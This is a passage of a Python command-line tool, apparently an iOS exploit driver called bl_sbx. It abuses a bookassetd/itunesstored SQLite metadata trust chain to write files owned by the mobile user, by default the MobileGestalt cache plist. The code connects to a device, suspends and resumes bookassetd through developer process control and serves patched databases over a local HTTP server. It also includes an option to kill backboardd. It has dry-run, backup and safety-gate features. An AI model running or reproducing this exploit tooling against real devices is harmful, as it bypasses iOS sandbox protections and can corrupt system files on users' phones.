                log("device chain failed; restoring original Media files")
                errors = restore_backups(afc, backup_records, log=log)
                if errors:
                    log(
                        "WARNING: restore errors; manual recovery needed: "
                        + "; ".join(errors)
                    )
            if stopped:
                try:
                    _signal_named_process(
                        os_trace, pc, "bookassetd", DARWIN_SIGCONT, log=log
                    )
                except Exception as exc:
                    log(f"failed to resume bookassetd: {exc}")
            raise
    finally:
        server.stop()
        log("stopped local HTTP server")


def run_device(
    args: argparse.Namespace,
    *,
    modules=None,
    log=log_message,
) -> dict:
    target = validate_target_path(args.target)
    if args.book_uuid:
        validate_book_uuid(args.book_uuid)
    if not args.mobilegestalt:
        raise ValidationError(
            "--mobilegestalt PATH is required for device mode"
        )
    mg_input = Path(args.mobilegestalt)
    if not mg_input.is_file():
        raise ValidationError(f"MobileGestalt input not found: {mg_input}")
    if not isinstance(args.http_port, int) or not 0 <= args.http_port <= 65535:
        raise ValidationError("--http-port must be in 0..65535")
    bind_host = args.http_host or detect_host_ip()
    validate_bind_host(bind_host)
    timeouts = {
        "uuid": clamp_timeout(
            args.uuid_timeout, 60.0, MAX_UUID_TIMEOUT, "uuid timeout"
        ),
        "failure": clamp_timeout(
            args.failure_timeout, 30.0, MAX_FAILURE_TIMEOUT, "failure timeout"
        ),
        "success": clamp_timeout(
            args.success_timeout, 90.0, MAX_SUCCESS_TIMEOUT, "success timeout"
        ),
        "tunnel": clamp_timeout(
            args.tunnel_timeout, 30.0, MAX_TUNNEL_TIMEOUT, "tunnel timeout"
        ),
    }
    if modules is None:
        modules = load_device_modules()
    lockdown = connect_lockdown(modules, args.udid, log=log)
    device_info = get_device_info(lockdown)
    log(
        "device: "
        f"{device_info.get('MarketingName') or 'unknown'} "
        f"iOS {device_info.get('ProductVersion') or '?'} "
        f"build {device_info['BuildVersion']} "
        f"product {device_info['ProductType']}"
    )
    warnings = check_safety_gates(
        device_info["BuildVersion"], device_info.get("ProductVersion")
    )
    for warning in warnings:
        log("WARNING: " + warning)
    log("validating MobileGestalt plist against device identity")
    load_and_validate_mobilegestalt(
        mg_input, device_info["BuildVersion"], device_info["ProductType"]
    )

    workdir = (
        Path(args.backup_dir)
        if args.backup_dir
        else Path(tempfile.mkdtemp(prefix="bl_sbx_"))
    )
    workdir.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")

    tunnel = None
    if args.rsd:
        rsd_address, rsd_port = parse_rsd_endpoint(args.rsd)
        log(f"using existing RSD tunnel {rsd_address}:{rsd_port}")
    else:
        tunnel = start_tunnel(args.udid, timeouts["tunnel"], log=log)
        rsd_address, rsd_port = tunnel.address, tunnel.port

    async def runner():
        async with modules.RemoteServiceDiscoveryService(
            (rsd_address, rsd_port)
        ) as rsd:
            loop = asyncio.get_running_loop()

            def blocking():
                with modules.DvtSecureSocketProxyService(rsd) as dvt:
                    pc = modules.ProcessControl(dvt)
                    return _device_flow(
                        modules=modules,
                        service_provider=rsd,
                        pc=pc,
                        args=args,
                        device_info=device_info,
                        target=target,
                        bind_host=bind_host,
                        timeouts=timeouts,
                        workdir=workdir,
                        stamp=stamp,
                        warnings=warnings,
                        log=log,
                    )

            return await loop.run_in_executor(None, blocking)

    try:
        return asyncio.run(runner())
    finally:
        if tunnel is not None:
            tunnel.stop(log=log)


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=(
            "Clean-room bl_sbx host tool: itunesstored/bookassetd SQLite "
            "metadata trust chain for mobile-owned file writes."
        )
    )
    parser.add_argument(
        "--prepare",
        metavar="DIR",
        help="host-only dry-run: write patched DBs, plists and plan.json into DIR",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="print the device plan without connecting to a device",
    )
    parser.add_argument(
        "--yes",
        action="store_true",
        help="confirm and execute the device chain (required without --dry-run)",
    )
    parser.add_argument("--udid", help="device UDID (optional if one device is connected)")
    parser.add_argument(
        "--book-uuid",
        help="bookassetd SystemGroup UUID (otherwise discovered from syslog)",
    )
    parser.add_argument(
        "--target",
        default=DEFAULT_TARGET,
        help="mobile-owned target path (default: MobileGestalt cache plist)",
    )
    parser.add_argument(
        "--mobilegestalt",
        metavar="PATH",
        help="input com.apple.MobileGestalt.plist to validate and upload",
    )
    parser.add_argument(
        "--http-host",
        help="explicit host IP to bind/advertise the artifact HTTP server",
    )
    parser.add_argument(
        "--http-port",
        type=int,
        default=0,
        help="artifact HTTP port (0 = ephemeral for device; 8080 in prepare)",
    )
    parser.add_argument(
        "--respring",
        action="store_true",
        help="kill backboardd after success (off by default)",
    )
    parser.add_argument("--build-version", default=DEFAULT_BUILD_VERSION)
    parser.add_argument("--product-type", default=DEFAULT_PRODUCT_TYPE)
    parser.add_argument("--product-version")
    parser.add_argument("--zurl", default=DEFAULT_ZURL)
    parser.add_argument("--media-root", default=DEFAULT_MEDIA_ROOT)
    parser.add_argument(
        "--backup-dir",
        help="local working/backup directory (default: temp dir for device)",
    )
    parser.add_argument("--uuid-timeout", type=float)
    parser.add_argument("--failure-timeout", type=float)
    parser.add_argument("--success-timeout", type=float)
    parser.add_argument("--tunnel-timeout", type=float)
    parser.add_argument(
        "--rsd",
        metavar="HOST:PORT",
        help="use an already-running RSD tunnel instead of starting one",
    )
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)

    if args.prepare:
        try:
            port = args.http_port if args.http_port != 0 else DEFAULT_PREPARE_PORT
            host = args.http_host or "127.0.0.1"
            plan = prepare_artifacts(
                args.prepare,
                book_uuid=args.book_uuid
                or "00000000-0000-0000-0000-000000000000",
                host=host,
                port=port,
                target_path=args.target,
                media_root=args.media_root,
                zurl=args.zurl,
                build_version=args.build_version,
                product_type=args.product_type,
                product_version=args.product_version,
                mobilegestalt_path=args.mobilegestalt,
            )
            print(json.dumps(plan, indent=2, sort_keys=True))
            return 0
        except BlSbxError as exc:
            print(f"[bl_sbx] error: {exc}", file=sys.stderr)
            return 1

    if not args.dry_run and not args.yes:
        parser.print_usage(sys.stderr)
        print(
            "[bl_sbx] error: pass --yes to run on device, --dry-run to preview, "
            "or --prepare DIR for host-only artifacts",
            file=sys.stderr,
        )
        return 2

    if args.dry_run:
        try:
            plan = build_device_plan(args)
            print(json.dumps(plan, indent=2, sort_keys=True))
            return 0
        except BlSbxError as exc:
            print(f"[bl_sbx] error: {exc}", file=sys.stderr)
            return 1

    try:
        result = run_device(args)
        print(json.dumps(result, indent=2, sort_keys=True))
        return 0
    except BlSbxError as exc:
        print(f"[bl_sbx] error: {exc}", file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        print("[bl_sbx] interrupted", file=sys.stderr)
        return 130


if __name__ == "__main__":
    raise SystemExit(main())
